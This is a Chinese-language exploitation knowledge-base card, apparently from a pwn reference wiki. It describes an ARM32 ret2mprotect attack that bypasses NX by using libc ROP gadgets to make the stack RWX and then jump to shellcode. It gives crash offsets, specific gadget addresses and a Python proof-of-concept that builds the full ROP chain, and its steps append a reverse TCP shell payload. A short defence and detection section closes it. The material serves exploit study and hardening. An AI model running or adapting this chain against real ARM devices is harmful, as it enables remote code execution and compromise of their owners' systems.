---
id: binary-pwn-rop-arm32-ret2mprotect-stack-rwx-blx-sp
title: ARM32 ret2mprotect 绕过 NX：ROP 调 mprotect 把线程栈页改 RWX，BLX SP 执行链后 shellcode（BX LR 滑板续链）
type: scenario
domain: binary
path: binary/pwn/rop
technique: arm32-ret2mprotect-bxlr-slide-stack-shellcode
tags:
- pwn
- arm
- arm32
- rop
- mprotect
- ret2mprotect
- shellcode
- nx-bypass
- gadget
- libc
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1246
  verified_at: '2026-12-14T11:52:54+08:00'
  notes: 已对照原文全文与唯一图片01核对：函数反汇编帧布局（push {fp,lr}、sub sp,0xa0、r0-r3 存 [fp,-0x98~-0xa4]、ldr r3,[fp,-0x98];str r3,[fp,-8]）与卡片一致；BX 的 LSB→CPSR.T 说明、pthread 栈 mmap(PROT_NONE)+mprotect(RW) 的 guard page 分析、ragg2 Bruijin PC=144/SP=148 与 LSB+1、ropper ARMTHUMB 双列偏移、libc-2.28 基址 0xb6e5a000 及各 gadget 偏移均与原文一致。发现 PoC 简化链漏掉 pop 占位字导致错位（如 pop {r3,r7,pc} 后缺 r7 JUNK、pop {r0,r3,r4,r6,r7,pc} 缺 r4/r7 JUNK、add r0,sp,#4 前缺 pop {lr};bx r3 设置），已按原文 overflowgen 脚本逐字修正为完整链。原文未标注受影响版本（libc-2.28 为测试环境），无 CVE。未实际复现。
url: /docs/binary/pwn/rop/binary-pwn-rop-arm32-ret2mprotect-stack-rwx-blx-sp/
draft: false
kb_aliases:
- ARM32 ret2mprotect
- BX LR 滑板
- pop {pc} 滑板续链
- BLX SP 执行栈上 shellcode
- mprotect 栈页 RWX
- ragg2 Bruijin 偏移
- ARM 线程栈 guard page
---

## 一句话结论

ARM32 栈溢出且栈不可执行时，用 libc gadget 拼 ROP 链调用 `mprotect(页对齐的栈地址, 大长度, 0x7)` 把当前线程栈所在页改成 RWX，最后经 `BLX SP` 跳到紧跟在 ROP 链后的 shellcode 执行；对于以 `BX LR` 结尾的 gadget，先把 LR 指向一个 `pop {pc}` 滑板 gadget，即可让每个 `BX LR` 返回后从栈上弹出下一个 gadget，等价于普通 `pop {pc}` 续链。

## 原理

- **溢出与 PC 控制**：URL 参数被拷入非叶函数局部缓冲区，覆盖保存的 `LR`（和 `R11`/帧指针）；函数尾声弹栈恢复时把攻击者地址装入 `PC`。ARM 的 `BX` 会把目标地址 LSB 复制到 `CPSR.T` 选择 ARM/Thumb 模式，随后 `PC` 自身 LSB 被清零，所以 0x41414141 显示为 0x41414140——构造链地址时 Thumb gadget 需置 LSB=1。
- **线程栈与 NX**：glibc pthread 用 `mmap(PROT_NONE)` 分配 8MB+guard，再 `mprotect` 把其中 8MB 设为 RW，栈从高地址向下生长，顶部无权限区充当 guard page。溢出发生在工作线程栈上，SP 位于已加载库上方的匿名 RW 段而非主 `[stack]`；该区域可写但不可执行（NX），因此需要 mprotect 改权限。
- **mprotect 参数准备**（`int mprotect(void *addr, size_t len, int prot)`）：
  - `r0`：栈上 shellcode 附近、按 4096 页对齐的地址。原文用 `add r0, sp, #4; blx r3` 取 SP 邻近值，再 `and r0, r0, r1`（`r1=0xFFFFF001`）做页对齐；`addr` 取小于 shellcode 地址的页边界即可。
  - `r1`：足够大的长度（原文 0x01010101）保证覆盖 shellcode 所在页。
  - `r2`：0x7 = `PROT_READ|PROT_WRITE|PROT_EXEC`；原文用 `0xFFFFFFFF-0x29` 存 `r6` 再 `adds r6, #0x31` 构造（0xFFFFFFD6+0x31=0x7），绕开缺少直控 `r2` gadget 的问题。
- **BX LR 滑板续链**：很多 libc gadget 以 `bx lr` 结尾。把 LR 指向 `pop {pc}` 滑板（如 libc 偏移 0x000db434），gadget 的 `bx lr` 返回即跳到滑板，滑板从栈弹出下一个 gadget 地址继续链；于是只需在栈上按序摆地址，不必为每个 `bx lr` gadget 单独设置 LR。注意 `bl`/`blx` 会用 `PC+4` 改写 LR，链中遇到带 `bl` 的 gadget 后要重新把 LR 恢复为滑板地址。
- **收尾**：最后一个 gadget 为 `blx sp`（Thumb 入口，地址 LSB=1），此时 SP 指向紧跟 ROP 链的 shellcode，跳过去即在已改为 RWX 的栈页上执行。
- **偏移获取**：用 ragg2 的 Bruijin 模式（`ragg2 -r -P 250`）发送后从崩溃寄存器反查偏移；ragg2 生成的模式不避开字节 0x31（'1'），LSB 可能命中 '1' 导致 Thumb 位干扰，原文实测 PC 偏移 144、SP 偏移 148，查询不到时按 +1 再试。
- **Thumb gadget 复用**：32 位 ARM 指令可被拆成两条 16 位 Thumb 指令重新解释；ropper 设 `arch ARMTHUMB` 时会给出红色/绿色两列偏移，绿色为 Thumb 入口（LSB=1），执行时内核自动切 Thumb 模式。

## 触发条件

- ARM32（arm-32-little）动态链接程序，存在覆盖保存 LR 的栈溢出；无 PIE 或已获得 libc/代码基址；未启用 canary 或 canary 已泄露。
- 栈页不可执行（NX 开启）但 `mprotect` 系统调用未被 seccomp/沙箱禁用，且允许把栈页改为可执行。
- libc 中存在可用 gadget：弹栈装参（`pop {r0,...}` 或组合 gadget）、页对齐 gadget（`and r0, r0, r1; bx lr`）、常量构造 gadget、`mov r2, r6; blx r3`、`blx sp`、`pop {pc}` 滑板。
- 溢出发生在线程栈或主栈，SP 附近有足够空间存放 ROP 链与 shellcode。

## 利用步骤

1. 调试器附加目标进程，查看内存映射（r2 `dmm`/`dm`）确认 libc 基址与溢出所在线程栈区域（RW 匿名段，非主 stack）。
2. 发送 Bruijin 模式确定偏移（示例 PC=144、SP=148），并注意 LSB 差一问题。
3. 用 ropper（`--file libc.so --console`，ARM/ARMTHUMB）搜索并确定各 gadget 偏移。
4. 按序构造 ROP 链：`pop {r3,r7,pc}` 装入后续 gadget 地址 → 用组合 gadget 把 `SP+4` 装入 `r0` 并 `and` 对齐 → 用常量构造 gadget 得到 `r2=7` → `pop {r1,pc}` 设 `r1=0x01010101` → 跳到 libc `mprotect` → `blx sp`。
5. 链末尾直接附加反向 TCP shell 的 ARM shellcode（如 Azeria 教程版本），发送 payload 后由目标回连监听端口。
6. 开发过程中逐 gadget 验证：先只加一个 gadget 发送，在调试器里核对 PC 与寄存器是否符合预期，再逐步加长链。

## PoC

核心链（偏移基于原文 libc-2.28，基址 0xb6e5a000，实际环境需重算）：

```python
import struct
base = 0xb6e5a000
p32 = lambda off: struct.pack('<I', base + off)
shift = 144                      # 覆盖到保存 LR 的偏移
chain  = b'A' * shift
chain += p32(0x00103251)         # (1) pop {r3, r7, pc}
chain += p32(0x0000220f)         # (1 p1) r3 -> pop {r0, r3, r4, r6, r7, pc}
chain += p32(0x56565656)         # (1 p2) r7: JUNK
chain += p32(0x0005c038)         # (1 p3)/(2) pop {lr}; bx r3
chain += p32(0x000db435)         # (2 p1) lr -> pop {pc} 滑板 (Thumb, LSB=1)
chain += p32(0x00024cb4)         # (3 p1)/(5) and r0, r0, #1; bx lr
chain += p32(0x00103251)         # (3 p2)/(7) r3 -> pop {r3, r7, pc}
chain += p32(0x54545454)         # (3 p3) r4: JUNK
chain += p32(0xffffffff - 0x29)  # (3 p4) r6: 0xffffffd6, 供 adds 得 0x7
chain += p32(0x57575757)         # (3 p5) r7: JUNK
chain += p32(0x00012f6f)         # (3 p6)/(4) adds r6, #0x31; bx r0 -> r6=7
chain += p32(0x0003ea84)         # (5 p1)/(6) mov r2, r6; blx r3
chain += p32(0x00116b80)         # (7 p1)/(9) pop {r1, pc}
chain += p32(0x57575757)         # (7 p2) JUNK
chain += p32(0x0005c038)         # (7 p3)/(8) pop {lr}; bx r3
chain += p32(0x000db435)         # (8 p1) lr -> pop {pc} 滑板
chain += p32(0xfffff001)         # (9 p1) r1: 页对齐掩码
chain += p32(0x00103251)         # (9 p2)/(10) pop {r3, r7, pc}
chain += p32(0x00103251)         # (10 p1)/(11) r3 -> pop {r3, r7, pc}
chain += p32(0x56565656)         # (10 p2) r7: JUNK
chain += p32(0x00107cb4)         # (10 p3) add r0, sp, #4; blx r3
chain += p32(0x00024e54)         # (11 p1)/(13) and r0, r0, r1; bx lr
chain += p32(0x57575757)         # (11 p2) r7: JUNK
chain += p32(0x0005c038)         # (11 p3)/(12) pop {lr}; bx r3
chain += p32(0x000db435)         # (12 p1) lr -> pop {pc} 滑板
chain += p32(0x00116b80)         # (13 p1)/(14) pop {r1, pc}
chain += p32(0x10101010)         # (14 p1) r1: 长度
chain += p32(0x000d22d0)         # (14 p2) mprotect
chain += p32(0x00034d1d)         # blx sp (Thumb)
chain += shellcode               # 反向 TCP shell，紧跟链后
```

## 变体与关联

- 变体：栈不可写或空间不足时，mprotect 目标换成 BSS 页再 `read` 写入 shellcode，见 [[binary-pwn-rop-mprotect-bss-rwx-read-shellcode]]、[[binary-pwn-rop-i386-ret2mprotect-pop3-read-shellcode]]。
- 变体：x86 上用 `jmp rsp` 替代 `blx sp` 完成 ROP→shellcode 切换，见 [[rop-mprotect-jmprsp-shellcode-transition]]；AArch64 用 ret2csu 供参版本见 [[binary-pwn-rop-aarch64-ret2csu-mprotect-shellcode]]。
- 关联 ARM32 续链与供参：[[binary-pwn-rop-arm32-ret2libc-bl-callsite-continuation]]（BL 调用点续链）、[[binary-pwn-rop-arm32-composed-gadget-r0-from-r7-blx-r3]]（组合 gadget 供参）、[[binary-pwn-rop-arm32-ret2csu-csu-init-loop-gadget]]。
- 边界：mprotect 被 seccomp 过滤、W^X 策略（PaX/SELinux 禁止可写页转可执行）、PIE+ASLR 未知基址、栈页对齐后不含 shellcode 时失效。

## 检测与防御

- 防御：启用 PIE + ASLR + 栈 canary；用 seccomp 过滤 `mprotect`/`mmap` 的可执行权限请求；启用 W^X（禁止同时可写可执行页）与 ARMv8.5 BTI/PAC。
- 检测（运行时）：监控进程把栈/匿名页改为 `PROT_EXEC` 的 mprotect 调用；PC 落在匿名 RWX 段；子进程出现回连。
- 检测（分析侧）：请求/输入中出现连续 4 字节 gadget 地址、`pop {pc}`/`blx sp` 序列是 ARM ROP 链的典型链形。
